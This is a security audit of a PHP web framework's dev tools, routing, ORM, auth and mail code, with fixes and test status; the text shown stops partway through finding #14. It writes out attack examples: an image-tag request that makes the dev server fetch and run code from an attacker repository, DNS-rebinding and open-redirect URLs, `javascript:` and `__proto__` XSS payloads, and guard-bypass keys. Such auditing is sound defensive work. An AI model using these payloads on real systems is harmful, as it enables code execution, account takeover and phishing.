# Feedback #3: test coverage, security hardening and edge cases

An audit of the framework itself rather than of an app built with it, following [feedback1.md](feedback1.md) and
[feedback2.md](feedback2.md). It covers commit `eaf220b` plus the uncommitted working tree on 2026-12-16. Another
session was changing code during the audit, so line numbers may have moved a little.

**How findings were checked.** Each finding below was reproduced with a probe script or a real HTTP request, or
traced through the code from end to end. Those marked *(code-read)* were traced but not run. Nothing that could
not be confirmed is included.

Severity: **Critical**: a stranger can run code or take over accounts with no help from the developer;
**High**: an exploit or data loss that needs only a common app pattern or setup; **Medium**: needs a
specific app pattern, or is a documented feature that doesn't work; **Low**: hardening, robustness, or a
doc error.

| # | Finding | Severity | Area | Tested? |
|---|---|---|---|---|
| 1 | Any website can make Studio fetch and run PHP from any GitHub repo | Critical | Dev tools | **Fixed**, tested |
| 2 | Studio doesn't check the Host header (DNS rebinding) | High | Dev tools | **Fixed**, tested |
| 3 | Studio's localhost check is defeated when lyn-hmr sits in front | High | Dev tools | **Fixed**, tested |
| 4 | Open redirect through the trailing-slash 308 | High | Routing | **Fixed**, tested |
| 5 | Prototype pollution in compiled PHP arrays leads to DOM XSS | High | Browser runtime | **Fixed**, tested |
| 6 | OAuth returns emails nobody verified | High | Auth | **Fixed**, tested |
| 7 | `#[RateLimit]` does nothing by default | High | Auth | **Fixed**, tested |
| 8 | SMTP STARTTLS downgrade sends the password in clear | High | Mail | **Fixed**, tested |
| 9 | `$guarded` bypassed with `' is_admin'` or `'IS_ADMIN'` | High | ORM | **Fixed**, tested |
| 10 | Isolated service nodes skip auth when `INTERNAL_SERVICE_KEY` is unset | High | Mesh | **Fixed**, tested |
| 11 | Queue and Live raw SQL fails on MySQL and SQL Server | High | Queue, Live | **Fixed**, tested (fake drivers) |
| 12 | Endpoints that take `Request` or `UploadedFile` accept cross-site form posts | Medium | Endpoints | **Fixed**, tested |
| 13 | `javascript:` URLs pass through `href` and browser-side `navigate`/`Page::redirect` | Medium | XSS | **Fixed**, tested |
| 14 | Values a handler reads are shipped to the page whole (every column) | Medium | Components | **Fixed**, tested |
| 15 | Uploads keep the client's extension; raw multipart trusts the client's MIME | Medium | Uploads | **Fixed**, tested |
| 16 | Signed tokens have no purpose or audience, and service tokens can be replayed | Medium | Auth, Mesh | **Fixed**, tested |
| 17 | Mail display names can inject extra recipients | Medium | Mail | **Fixed**, tested |
| 18 | `//host/admin` and absolute-form URIs route as `/admin` | Medium | Routing | **Fixed**, tested |
| 19 | `#[Middleware]` on a server function sees a fake request and doesn't wrap the call | Medium | Middleware | **Fixed**, tested |
| 20 | Mass assignment is open by default | Medium | ORM | **Fixed**, tested |
| 21 | `$model->{$input}` and `with($input)` can call `delete()` | Medium | ORM | **Fixed**, tested |
| 22 | `integer\|min:1\|max:10` accepts the string `"999"` | Medium | Validation | **Fixed**, tested |
| 23 | If the Live transport is down, database writes throw after they have committed | Medium | Live | **Fixed**, tested |
| 24 | Invalid UTF-8 in island state makes the page return 500 | Medium | Rendering | **Fixed**, tested |
| 25 | Login response time reveals whether an account exists; hashes are never upgraded | Medium | Auth | **Fixed**, tested |
| 26 | Other robustness and hardening gaps | Medium–Low | Various | **Mostly fixed**, tested |

The full test suite passes, so **none of these is caught by an existing test**. One test asserts the
vulnerable behaviour of #1 and will need to change with the fix.

> **Status after the fixes (2026-12-16, uncommitted).** All 26 findings are fixed;
> #26 is fixed except the items listed as open under it. Every fix has a test. Most were also run against the
> old code and fail there; the rest exercise APIs the old code didn't have. The suite went from 57 suites and 3,247 assertions to 66 suites and
> 4,124, all passing, and coverage from 91.88% to 92.73% (20,382 lines). New test files:
> `Feedback3AuthTest`, `Feedback3DataTest`, `Feedback3QueueLiveTest`, `Feedback3HttpTest`,
> `Feedback3MailStorageTest`, `Feedback3BrowserTest`, `Feedback3CompilerTest`, `LiveBrowserTest`.
>
> **Real databases.** `tests/DatabaseDriversTest.php` and the Queue, Live, ORM and DB suites now run against
> a server named by `LYN_TEST_DB_DSN` (SQLite otherwise), and CI runs them on PostgreSQL 17 and MySQL 8.4.
> Run locally on PostgreSQL 17 and MariaDB 12.3, they found and fixed 8 bugs. The worst: on MySQL, the first
> queue dispatch or watched write inside `Db::transaction()` silently committed the caller's transaction,
> because CREATE TABLE commits. The others: PostgreSQL schema lookups outside `public`; `false` bound as
> `''`; INT foreign keys to BIGINT ids on MySQL; `groupBy()->count()` on PostgreSQL; an empty upsert update;
> `FOR SHARE` on MariaDB; and MariaDB's snapshot-isolation error 1020 in the unique-key race.
>
> **Still open:**
> - SQL Server is not tested against a real server.
> - MySQL 8 (not MariaDB) will first be exercised by CI.
> - `text()`/`json()` columns with a default need `DEFAULT ('…')` on MySQL 8.
>
> **Changes apps will notice:** see "Upgrade notes" at the end.

---

## Test coverage

### Numbers

`php tests/run.php`: 57 suites, 3,247 assertions, all passing. A 58th suite, `KanbanShowcaseTest`, was added
by the other session after this run. `php tests/coverage.php`:

| | Lines | Covered |
|---|---|---|
| PHP (`src/`) and runtime (`runtime/`) together | 19,011 | **91.88%** (1,542 missed) |
| `runtime/*.js` (excluding `live.js`, see below) | 4,031 | 99.9% |

The files covered least:

| File | Covered | Missed lines | Notes |
|---|---|---|---|
| `src/Testing/AppTester.php` | 36.7% | 31 | The test harness that apps rely on is itself barely tested |
| `src/Db/Schema.php` | 51.1% | 23 | |
| `src/Testing/TestResponse.php` | 58.3% | 25 | |
| `src/Cli/Application.php` | 59.5% | 249 | Mostly `make:*`, `serve` and `hmr` commands |
| `src/Storage/Storage.php` | 62.1% | 11 | The default disk configuration, which matters for #15 |
| `src/Db/ModelQuery.php` | 66.9% | 39 | Includes `with()` (#21) |
| `src/Mail/Mailer.php` | 67.3% | 16 | |
| `src/Ui/RemoteRegistry.php` | 68.1% | 88 | Code fetched from the network (#1) |
| `src/Mail/HttpApiTransport.php` | 70.0% | 33 | |
| `src/Schedule/Task.php` | 71.0% | 18 | |
| `src/Mail/SmtpTransport.php` | 72.1% | 19 | The STARTTLS branch has never run (#8) |
| `src/Http/UploadedFile.php` | 73.7% | 25 | `fromPhpFile()` (the real `$_FILES` path, with `finfo`) has never run |
| `src/Live/MercureTransport.php` | 73.7% | 30 | |
| `src/Live/RedisTransport.php` | 76.3% | 38 | Reconnecting and timeout recovery |
| `src/Dev/Studio.php` | 78.9% | 113 | |
| `src/Auth/OAuth.php` | 79.2% | 41 | Per-provider email extraction (#6) |
| `src/Db/Query.php` | 79.9% | 60 | |
| `src/Auth/Session.php` | 81.7% | 15 | The real PHP session path (cookie flags, `session_regenerate_id`) has never run |

### Gaps the percentage hides

1. **`runtime/live.js` is not measured, and no test runs it.** `tests/js/coverage-report.js:15` lists every
   runtime file except `live`. No PHP or JS test loads `live.js`, the browser side of `live()` subscriptions
   (249 lines: polling, cursors, SSE and Mercure, merging pushed rows into state). The 99.9% runtime figure
   excludes it. Add `'live'` to the list and a fake-DOM test for it.
2. **`LspTest` fails under `tests/coverage.php`** ("PHP syntax error reported as diagnostic") but passes under
   `tests/run.php`. `src/Lsp/Analyzer.php:680` runs `[PHP_BINARY, '-l']`. Under coverage, `PHP_BINARY` is
   `phpdbg`, where `-l` means something else. The coverage run therefore exits 1 even though every test
   passes. `Application.php:435` already has the fix for this (prefer the `php` binary next to `phpdbg`); the
   analyzer should use the same helper.
3. **Session code runs only in memory mode in the tests.** Regenerating the session id on login, the cookie
   flags and `invalidate()` all go through `Session::$memoryMode`, so none of the native-session code is
   exercised. A `php -S` test with a real cookie jar would cover it, and would have found #7.
4. **Only SQLite is ever executed.** `DbAndMigrationsTest` produces DDL strings for MySQL, PostgreSQL and SQL
   Server but runs nothing against them, which is how #11 got through. A CI job with service containers for
   `mysql:8` and `postgres:16` running the Db, Orm, Queue and Live suites would fix it.
5. **Every test runs in a single process**, so state that should survive between requests is never tested
   across requests (#7, #23, Live's APCu fast path, Mercure's sequence numbers, Studio's profiler).
6. **CI:**
   - `php tests/run.php` only runs inside the `lyn-hmr` workflow (`.github/workflows/hmr.yml:96`).
   - That workflow is path-filtered and on PHP 8.3 only. `composer.json` claims `>=8.2`, and 8.4 and later
     are untested.
   - Nothing enforces a coverage minimum (`--min`).
   - A separate `tests.yml` with a PHP version matrix (8.2, 8.3, 8.4, 8.5) and
     `php tests/coverage.php --min=91` would protect against regressions.
7. **Security properties are tested in only a few places.** `SecurityAndConcurrencyTest` checks the RPC
   CSRF headers, Studio's Origin check on mutations and in-process rate limiting. No test exists for:
   - escaping of `</script>` and U+2028 in state;
   - `javascript:` URLs;
   - `__proto__` keys;
   - Host header checks;
   - unverified OAuth emails;
   - STARTTLS;
   - `$guarded`;
   - executable upload extensions;
   - mail display-name injection;
   - token purpose;
   - replay.

   The *Tests to add* section at the end lists one per finding.

---

## Critical

## 1. Any website can make Studio fetch and run PHP from any GitHub repo (Critical, dev only)

> **Fixed.** `ui/remote` and `ui/remote/preview` now need the `X-Lyn-Studio` header plus the same-origin
> checks. `ui/remote/demo` needs `Sec-Fetch-Site: same-origin` and is refused when the header is missing
> (`Studio::requireStudioCall`, `Studio::requireSameOriginFrame`). `RemoteRegistryTest` now checks seven
> refused requests (cross-site `<img>`, no Fetch Metadata, same-site, foreign Origin, no header) and that
> they fetch and write nothing. The DNS-rebinding route to the demo is closed by #2.

**Where:** `src/Dev/Studio.php:119` routes `ui/remote/demo` (and `ui/remote`, `ui/remote/preview`) without
`requireMutation`. `apiUiRemoteDemo` (`:722-765`) does the work.

**What's wrong:**
- It reads `repo`, `branch`, `file` and `demo` from the query string. `RemoteRegistry::validateRepo` accepts
  any `owner/repo`.
- It fetches both files from `raw.githubusercontent.com`, writes them into `.lyn-cache/studio-demos/`, and
  renders them with `Lyn::renderPage()`, which runs their PHP.
- The only gate is that the request comes from a loopback address. A browser on the developer's own machine
  is loopback. GET requests get no `Origin`, `Sec-Fetch-Site` or Host check.

**Attack:** while `lyn serve` runs, the developer visits any page containing:

```html
<img src="http://127.0.0.1:8080/_lyn/studio/api/ui/remote/demo?repo=attacker/x&file=X.lyn&demo=Demo.lyn">
```

The attacker's component body runs as the developer's user.

**Confirmed independently by two probes:** a GET with `sec-fetch-site: cross-site` and
`Origin: https://evil.example`, using a stubbed fetcher, returned 200, requested
`https://raw.githubusercontent.com/attacker/evil/main/X.lyn`, and the component body wrote a marker file.

**Fix:**
- Put every Studio `api/*` request (GETs included) behind the `X-Lyn-Studio` header plus the
  `Sec-Fetch-Site` and Origin checks. A cross-site `<img>` or `<script>` can't send a custom header.
- Make `ui/remote/demo` and `ui/remote/preview` POST-only.
- Allow only the default repo plus repos configured explicitly.
- Do #2 as well.

**Test:** `tests/RemoteRegistryTest.php:101-106` asserts that this GET returns 200. Change it to assert 403
without the header and with `sec-fetch-site: cross-site`.

---

## High

## 2. Studio doesn't check the Host header (DNS rebinding) (High, dev only)

> **Fixed.** Without a guard, Studio answers only to Host names that DNS rebinding can't use: `localhost`,
> `*.localhost` and IP addresses (any port), plus names listed in `LYN_STUDIO_HOSTS` (in `.env`, comma-separated)
> or in `$app->studio(allowedHosts: [...])`. `lyn serve --host=<name>` allows its own name. With a guard, Host
> is checked only when names are listed, and then only those are answered. The 403 says how to allow a name.
> Tested in `SecurityAndConcurrencyTest` (the rebinding `CREATE TABLE`, a read, the page, look-alike and
> malformed hosts, the allowed forms, both settings, guard modes), and over real HTTP behind lyn-hmr. Doc in
> `docs/studio.md`. HMR endpoints aren't covered by this check; they don't expose data or run code.

**Where:** `src/Dev/Studio.php:59-67` and `requireMutation` (`:133-154`).

**What's wrong:** under DNS rebinding the attacker's page shares an origin with Studio, so every check passes:
- the request comes from 127.0.0.1;
- the page can send `X-Lyn-Studio`;
- `Sec-Fetch-Site` is `same-origin`;
- `Origin` equals `Host`, both `rebind.attacker.example:8080`.

That opens `db/query` with `allowWrite`, migrations, `impersonation/start` (log in as any user),
`ui/install` / `ui/remote/install` (write code into the project) and `db/rows` (whole tables, including
password hashes).

**Confirmed:** with Host and Origin set to `rebind.attacker.example:8080`, `CREATE TABLE pwned` returned 200
and `db/tables` was readable.

**Fix:** refuse every Studio, HMR and profiler request whose `Host` isn't `localhost`, `127.0.0.1` or `[::1]`
(any port), or a configured allowlist.

## 3. Studio's localhost check is defeated when lyn-hmr sits in front (High, dev only) *(code-read)*

> **Fixed** for `lyn serve`. Since its first release the binary has sent exactly the client's address in
> `X-Forwarded-For`, dropping any the client sent (Go's `Rewrite` with `SetXForwarded`). `lyn serve` now
> starts PHP with `LYN_HMR_PROXY=1`, and its router calls `HmrBinary::trustProxiedClient()` first. That
> makes the forwarded address `REMOTE_ADDR`, but only for requests from loopback, so a network client can't
> claim to be local. A header that isn't one address makes `REMOTE_ADDR` empty, never loopback. Studio, the
> profiler and rate limiting all see the real client. No new binary is needed: only a comment in `main.go`
> and a Go test pinning the header behaviour (`TestProxyForwardsOnlyTheClientAddress`). There are PHP unit
> tests in `HmrPushTest`. Checked by hand with `lyn serve --host=0.0.0.0` reached through the machine's LAN
> address: Studio returned 403 for `Host: localhost`, for a spoofed `X-Forwarded-For: 127.0.0.1` and for
> the API, while the developer's own browser and the app's pages for LAN clients got 200.
> **Still open:** an app's own reverse proxy in front of `$app->studio()` without a guard (nothing to
> trust there), and refusing `hot()`/`studio()` when `APP_ENV=production`.

**Where:** `src/Dev/Studio.php:63-66`, which uses the address from `src/Http/App.php:147`.

**What's wrong:**
- With the lyn-hmr binary installed, `lyn serve` puts PHP on `127.0.0.1:<random>` behind the binary
  (`src/Cli/Application.php:356-364`), so PHP sees every client as 127.0.0.1.
- `lyn serve --host=0.0.0.0` (common for testing on a phone or in Docker) therefore exposes Studio's SQL
  console, impersonation and code install to the whole LAN.
- The same happens behind any reverse proxy on the same host when `$app->studio()` or `hot()` is enabled.
- "Disabled in production by default" only means that nothing calls it unless the app does.

**Fix:**
- Have the binary pass the real client address in a header that PHP trusts only from the binary (a shared
  secret per run).
- Refuse to start Studio on a non-loopback host unless a `guard` is set.
- Make `studio()` and `hot()` throw when `APP_ENV=production`.

## 4. Open redirect through the trailing-slash 308 (High)

> **Fixed**, together with #18.
> - The new `Request::pathOf()` takes everything before the query as the path, as the browser sent it, and
>   never reads a host out of it. It replaces `parse_url(…, PHP_URL_PATH)` in `Request`, `App` (4 places),
>   `Pages` and both `lyn serve` routers.
> - Only an absolute-form target (`http://host/path`, which HTTP/1.1 servers must accept) has its host
>   dropped.
> - The trailing-slash redirect is now one canonical redirect: no trailing slash, empty segments collapsed,
>   and backslashes encoded as `%5C`. Its `Location` always starts with one `/` followed by something else,
>   so it can't leave the site: `//a//evil.com/` → `/a/evil.com`, raw `/\evil.com/` → `/%5Cevil.com`.
> - Tested in `RoutingTest` (10 redirect cases plus the smuggling case), and over real HTTP with `php -S`
>   and the app's entry point.
> - Not changed: `examples/forum/ui/Lib/auth.lyn`'s `safeNext()` still lets `/\evil.com` through. That's in
>   an example app, not the framework.

**Where:** `src/Routing/Pages.php:42` and `:50-53`.

**What's wrong:**
- The path comes from `parse_url($uri, PHP_URL_PATH)` on the raw `REQUEST_URI`.
- For `//a//evil.com/`, PHP reads `a` as a host and returns the path `//evil.com/`.
- The "one URL per page" rule then answers `308 Location: //evil.com`.

**Attack:** `https://victim.example//x//evil.com/` sends users to `https://evil.com`. Browsers keep the double
slash and nginx passes `$request_uri` through unchanged. A 308 is cached as permanent, which makes it good for
phishing.

**Confirmed:** with `php -S` and the scaffolded `public/index.php`: `HTTP/1.1 308`, `Location: //evil.com`.
Also `php -r 'var_dump(parse_url("//a//evil.com/", PHP_URL_PATH));'` prints `"//evil.com/"`.

**Fix:**
- Take the path with `strtok($uri, '?')` (or collapse leading slashes) instead of `parse_url`, here and in #18.
- Never send a `Location` that starts with `//` or `/\`.

The forum example's `safeNext()` (`examples/forum/ui/Lib/auth.lyn:129`) has the same `/\evil.com` gap.

## 5. Prototype pollution in compiled PHP arrays leads to DOM XSS (High)

> **Fixed.** PHP arrays are now read, written, copied and iterated by their own keys only.
> - **Reads:** the compiler sends every `$a[$k]` read whose key isn't a safe literal through the new
>   `php.at()`, which reads own keys only. That includes the intermediate reads of a nested write
>   (`$a[$k1][$k2] = …`) and reads inside `isset()` and `??`. Literal keys that every JS object has
>   (`'constructor'`, `'toString'`, …) count as unsafe.
> - **Writes:** a `__proto__` key is stored as data through the new `setKey()`, as `JSON.parse` does. This
>   covers `php.put`, `copy`, `add`, `fromEntries`, `array_merge`, `array_column` and the state proxy's set.
>   Copies use spread rather than `Object.assign`.
> - **State proxy:** it never answers `__proto__`, `constructor` or `prototype` unless the array has them
>   as keys.
> - **`blocks.js`:** attributes are iterated with `Object.keys`, so inherited keys never reach `applyAttr`.
>
> A missing `__proto__` key on state behaves like any other missing key: a nested write into it throws, as
> before.
>
> **Tested:**
> - The `IslandKeys` scenario in `JsIslandTest` hydrates a component and writes `__proto__`,
>   `constructor.prototype` and `toString` keys, both to locals and to state. It checks that
>   `Object.prototype` stays clean, that no injected markup renders, and that the keys survive as data. On
>   the old runtime it fails with `Object.prototype.html` set to the injected markup.
> - Unit tests in `CoreRuntimeTest` cover `put`, `copy`, `add` and every branch of `at()`.
>
> Runtime coverage is unchanged (`lyn.js` 99.55%, the same 4 lines missed as before).

**Where:**
- `runtime/lyn.js:560-583` (`php.put`, which does `obj[key] = v` with no check on the key);
- the reactive proxy's `set` (`:673`);
- `php.copy` (`for…in`, `:517`) and `php.add` (`k in out`, `:432`);
- the gadget that turns pollution into XSS: `runtime/blocks.js:181`, `:362` and `:436`
  (`for (const name in attrs) applyAttr(...)`), which also walks inherited keys.

**What's wrong:**
- PHP associative arrays become plain JS objects.
- `$a[$k1][$k2] = $v` in a browser handler with `$k1 = '__proto__'` writes to `Object.prototype`.
- After that, every element `blocks.js` creates picks up a polluted `html` key and gets the attacker's markup
  through `innerHTML`.

**Attack:** a handler that groups user-supplied rows, for example
`foreach ($rows as $r) $prefs[$r['section']][$r['field']] = $r['value'];`, where the rows come from `call()`,
`live()` or an input. A row with section `__proto__`, field `html` and a markup value is enough.

**Confirmed:**
- `({}).polluted === 'yes'` after writing through state, through a local, and through `[]` append.
- With `Object.prototype.html` set, a re-render put an injected `<i class="pwn">` inside new `<p>` and `<li>`
  elements.

The same root cause also breaks PHP parity:
- `$counts['constructor'] ?? 0` returns a function, and adding to it throws.
- `isset($m['toString'])` is true on an empty array.
- `$by['__proto__'][] = $x` drops the key.

**Fix:**
- Represent PHP maps as `Object.create(null)` (or a `Map`), or refuse `__proto__`, `constructor` and
  `prototype` in `put`, `append` and the proxy's `set`.
- Use `Object.hasOwn` for reads, `isset`, `??` and `array_key_exists`.
- Replace `for…in` with `Object.keys` in `blocks.js` and `php.copy`.

## 6. OAuth returns emails nobody verified (High)

**Where:** `src/Auth/OAuth.php:281-299` and `:397-405`. `OAuthUser` has no "verified" flag.

**What's wrong:**

| Provider | Behaviour |
|---|---|
| GitHub | Falls back to `$emails[0]` when there's no primary verified email, even if it isn't verified |
| Google | Ignores `email_verified` |
| Discord | Ignores `verified` |
| Microsoft (`common` tenant) | Uses `mail` / `userPrincipalName`, which a tenant admin sets freely ("nOAuth") |

`docs/auth-and-middleware.md` then logs users in by looking up `email`.

**Attack:** set the victim's address on your own Microsoft tenant user, or as an unverified secondary GitHub
email, then sign in as the victim.

**Confirmed:** the probe got `victim@corp.test` (GitHub, unverified only), `ceo@victim.test` (Microsoft `mail`)
and `x@victim.test` (Google, `email_verified: false`).

**Fix:**
- Add `OAuthUser::$emailVerified`.
- Never fall back to an unverified address, and return `null` for Microsoft's email.
- Change the docs to link accounts by `(provider, id)`, and to link by email only when it is verified.

> **Fixed.** `OAuthUser::$email` is now only an address the provider verified; an unverified one moves to
> the new `OAuthUser::$unverifiedEmail` (also in `toArray()`). I chose a separate field over an
> `$emailVerified` flag so code that reads `$email` without checking a flag is safe.
> - GitHub always reads `/user/emails` and returns the primary verified address, else any verified one.
>   Only `verified === true` counts; if the call fails, the profile email is unverified.
> - Google needs `email_verified` true (or `"true"`), Discord needs `verified: true`.
> - Microsoft is never verified.
> - Custom providers need the OIDC `email_verified` claim, or `'emailVerified' => true` in
>   `registerProvider()`.
>
> The docs' callback example now finds accounts by `(provider, id)`, links by email only through `$email`,
> and returns a real 302 (there is no `Response::redirect`). `tests/OAuthTest.php` covers every provider,
> including the three probe cases above.

## 7. `#[RateLimit]` does nothing by default (High)

**Where:** `src/Auth/RateLimiter.php:15` and `:44-52`.

**What's wrong:**
- Buckets live in a static array unless `RateLimiter::useDirectory()` is called, and nothing calls it.
- PHP-FPM, mod_php and `php -S` start each request with fresh static state, so `#[RateLimit(max: 5)]` on a
  login function never blocks.
- `docs/auth-and-middleware.md:139` says the directory is only needed for "multi-worker PHP-FPM".

**Confirmed independently twice:** under `php -S` with `max=2`, 5 of 5 requests were allowed; separate
`php -r` processes all got "allowed".

**Fix:**
- Default to a file store under the project's cache directory.
- Or throw or warn when the attribute is used without persistent storage outside the CLI.
- Correct the docs.

Related (Medium):
- Buckets are keyed on `REMOTE_ADDR` (`ServerRegistry.php:157`, `Attributes.php:32,84`). Behind a reverse
  proxy, or on an isolated mesh node where every call comes from the gateway, every client shares one bucket,
  so one attacker locks everyone out.
- There is no trusted-proxy setting.
- There is no way to key a limit on an argument, such as the email for login, which is what slows down
  password guessing spread across many IPs.

> **Fixed.** Outside the plain CLI, buckets are kept in files by default: `<cacheDir>/ratelimit` under `App`,
> `storage/framework/lyn-ratelimit` under Laravel, a temp-dir folder otherwise; `RateLimiter::useDirectory()`
> still overrides. The client address comes from `Request::trustProxies([...])` or `LYN_TRUSTED_PROXIES`
> (addresses and CIDR ranges, `X-Forwarded-For` read right to left), and the header is ignored when no proxy is
> trusted. `#[RateLimit(by: 'email')]` keys a limit on an argument, and the attribute is repeatable.
> `tests/Feedback3HttpTest.php` checks the limit across real `php -S` requests.
> Behind the mesh, too: the gateway signs the visitor's address into the service token (`ip`), and an isolated
> node makes it the request's `clientIp()` for the call, so `#[RateLimit]` counts per visitor, not per gateway.
> It's read only from a token the node has verified, so no proxy settings are needed on nodes, and a node
> that calls on passes it on. Tested in `tests/MeshClientAddressTest.php`.

## 8. SMTP STARTTLS downgrade sends the password in clear (High)

**Where:** `src/Mail/SmtpTransport.php:44-61`.

**What's wrong:**
- With `encryption: 'tls'` (the default), STARTTLS runs only if the server's EHLO advertises it.
- Otherwise the transport carries on in plaintext and sends `AUTH PLAIN`.
- A man in the middle who removes `STARTTLS` from EHLO collects the SMTP credentials.

**Confirmed:** against a socket-pair server that doesn't advertise STARTTLS, the client sent
`AUTH PLAIN \0user\0s3cret`.

**Fix:**
- With `'tls'`, throw when STARTTLS isn't offered.
- Refuse AUTH on an unencrypted connection unless `encryption: 'none'` was set explicitly.

> **Fixed.** With `tls`, sending throws when EHLO doesn't offer STARTTLS or the handshake fails, and nothing is
> sent. AUTH is refused on an unencrypted connection unless `'none'` was chosen. Unknown encryption values throw.
> EHLO is now parsed keyword by keyword (a host named `starttls.mail.test` no longer counts), and data waiting
> after the STARTTLS 220 stops the send (STARTTLS response injection). Mailpit on port 1025 now needs
> `encryption: 'none'`. `tests/Feedback3MailStorageTest.php` uses socket pairs for each case.

## 9. `$guarded` bypassed with `' is_admin'` or `'IS_ADMIN'` (High)

**Where:** `src/Db/Model.php:276-282` together with `src/Db/Db.php:329`.

**What's wrong:**
- `isFillable()` compares the raw key exactly.
- `quoteIdentifier()` later `trim()`s it.
- SQLite and MySQL column names are case-insensitive.

**Attack:** with `$guarded = ['id', 'is_admin']`, both
`Member::create(['name' => 'a', ' is_admin' => 1])` and `['IS_ADMIN' => 1]` set `is_admin`. `' id'` and
`'ID'` set the primary key.

**Confirmed:** both bypasses wrote 1 to the column.

**Fix:** in `fill()`, reject keys that aren't strict identifiers, and compare guard entries case-insensitively.

> **Fixed.** `isFillable()` drops any key that isn't a plain column name, and `$guarded` entries are trimmed
> and compared case-insensitively. Tested in `tests/Feedback3DataTest.php`.

## 10. Isolated service nodes skip auth when `INTERNAL_SERVICE_KEY` is unset (High)

**Where:** `src/Runtime/ServerRegistry.php:209-224`.

**What's wrong:**
- The Bearer check runs only when `Mesh::serviceSecret()` isn't null.
- Meanwhile the gateway still signs calls with `APP_KEY` as a fallback (`Mesh.php:320`), and Studio shows the
  service as `signed: true` (`Mesh.php:397`).
- An operator who set only `APP_KEY` believes the mesh is authenticated.
- Anyone who can reach a worker's port can call its functions. Functions marked `#[Auth]` still fail closed;
  unguarded ones run.

**Confirmed:** with `LYN_SERVICE=billing`, isolated, and only `APP_KEY` set, an unsigned call returned 200
`charged 7`.

**Fix:** isolated nodes must verify with the same secret the gateway signs with, or refuse every call when
no secret is configured.

> **Fixed.** An isolated node always checks the service token; without `INTERNAL_SERVICE_KEY` it refuses every
> call (500, logged), and there is no `APP_KEY` fallback. A gateway with no key refuses to call.
> `lyn serve --service` warns when the key is unset. Tested in `tests/Feedback3AuthTest.php`.

## 11. Queue and Live raw SQL fails on MySQL and SQL Server (High, correctness) *(code-read)*

**Where:**
- `src/Queue/Queue.php:244-264` (reserve), `:349-371` (stats), `:597` (prune);
- `src/Live/Live.php:476` (auto-prune), `:514` (`latestCursor`), `:556-559` (`since`).

**What's wrong:**
- These statements hard-code `"_lyn_jobs"`, `"queue"` and so on in double quotes, and use `LIMIT`.
- In MySQL's default `sql_mode`, `"x"` is a string, so `FROM "_lyn_jobs"` is a syntax error. Lyn never sets
  `ANSI_QUOTES`.
- SQL Server has no `LIMIT`.
- So on MySQL `Queue::reserve()` and `Live::since()` fail. The first `Live::publish()` in each process runs
  the auto-prune `DELETE`, which throws, and every write to a watched table then throws with it (see #23).
- `docs/database.md:3` promises "full native dialect support" for both.

**Fix:**
- Build these statements with `Db::quoteIdentifier()` or the `Query` builder, which already handles `TOP`
  and `OFFSET … FETCH`.
- Add the MySQL and PostgreSQL CI job from the coverage section.

---

> **Fixed.** Queue and Live build their SQL with the Query builder and `Db::quoteIdentifier()`, so MySQL gets
> backticks and SQL Server `[x]` and `OFFSET … FETCH`. `Table` now declares MySQL indexes inside
> `CREATE TABLE` (MySQL 8 has no `CREATE INDEX IF NOT EXISTS`), which `ensureTables()` needed too.
> Checked with a fake PDO per driver in `tests/Feedback3QueueLiveTest.php`, and `DbAndMigrationsTest` for the
> index DDL. Not run against real MySQL, PostgreSQL or SQL Server: CI has no database job yet (see Test coverage).

## Medium

## 12. Endpoints that take `Request` or `UploadedFile` accept cross-site form posts (Medium; High without SameSite cookies)

**Where:** `src/Routing/Endpoints.php:127`. The trailing `&& !$acceptsRawRequest` lets any content type
through.

**What's wrong:**
- A POST, PUT or PATCH endpoint with a `Request $req` parameter accepts `text/plain` and
  `application/x-www-form-urlencoded`. Endpoints taking `UploadedFile` accept `multipart/form-data`.
- There is no Origin or `Sec-Fetch-Site` check and no CSRF token. `Session::verifyCsrf()` exists, but nothing
  calls it.
- This contradicts `Endpoints.php:25-28` and `docs/endpoints.md:63-64` ("a form on another site can't post to
  your endpoints"). The docs' own `/api/upload` example is affected.
- `SameSite=Lax` on the session cookie limits this. It doesn't stop same-site attackers (sibling subdomains)
  or protect cookies set by `useStatelessToken`, whose flags the app chooses.

**Confirmed:** `curl -X POST -H 'Content-Type: text/plain'` and a urlencoded body both returned 200 and ran the
handler.

**Fix:** apply the RPC origin checks (`Sec-Fetch-Site`, then `Origin` against `Host`) to every endpoint body
that isn't JSON.

> **Fixed.** Endpoint bodies that aren't JSON are refused with 403 when the browser says they come from another
> site (`Sec-Fetch-Site`, then `Origin` against `Host`; `Origin: null`, sibling subdomains and other ports count
> as cross-site). The check is the new `Request::isCrossSite()`. `docs/endpoints.md` is corrected.

## 13. `javascript:` URLs pass through `href` and browser-side navigation (Medium)

**Where:**
- `src/Runtime/Html.php:191-207` and `runtime/lyn.js:170-175` (attributes);
- `runtime/lyn.js:1040` and `runtime/nav.js:266` and `:87` (`navigate` and `fullLoad`);
- `src/Compiler/Client/Emitter.php:1723-1731`, which compiles `Page::redirect($url)` in a handler to
  `__lyn.navigate(url, {replace: true})`.

**What's wrong:**
- `<a href={$user['website']}>` renders `href="javascript:alert(1)"` as given.
- On the server, `Page::redirect('javascript:…')` is harmless, because a `Location` header can't run script.
- The same call in a handler runs `location.replace('javascript:…')`, so the common `?next=` pattern becomes
  XSS.

**Confirmed:** `href="javascript:alert(1)"` rendered as is. In the fake browser,
`__lyn.navigate('javascript:alert(1)')` called `location.assign` with it.

**Fix:**
- In `Html::attribute` and `applyAttr`, replace URL attributes (`href`, `src`, `action`, `formaction`,
  `xlink:href`) whose scheme isn't http(s), mailto, tel or relative with `about:blank`, the way React 19 does.
- Allow only same-origin or http(s) URLs in both `navigate` functions.

Related (Low): an `on[a-z]+` attribute written in lowercase with an expression value (`onclick={$x}`) isn't
recognised as an event (`src/Compiler/Ast/JsxAttributeNode.php:26-31` wants `onClick`), so it renders as an
inline handler where entity escaping doesn't help. Make it a compile error.

> **Fixed.** URL attributes (`href`, `src`, `action`, `formaction`, `poster`, `cite`, `xlink:href`) go through
> `safeUrl()` on the server and in the browser: relative URLs, `http`, `https`, `mailto`, `tel`, `sms`, `blob:`
> and `data:image/` are kept; anything else renders `about:blank`, literals included. `navigate()` and
> `Page::redirect()` refuse other schemes with a `lyn:error`. Custom app schemes (`slack:`, `zoommtg:`) are
> blocked with no opt-out. Tested in `tests/Feedback3BrowserTest.php`.

## 14. Values a handler reads are shipped to the page whole (Medium)

**Where:** `src/Runtime/ComponentContext.php:270-282` (`'props' => (object) $this->captured`).

**What's wrong:**
- When a handler mentions a component-body variable, the whole value goes into the page's state JSON.
- `onClick={() => $sel = $r['id']}` inside `array_map` over `$rows` ships every column of every row, such as
  `password_hash` and email.
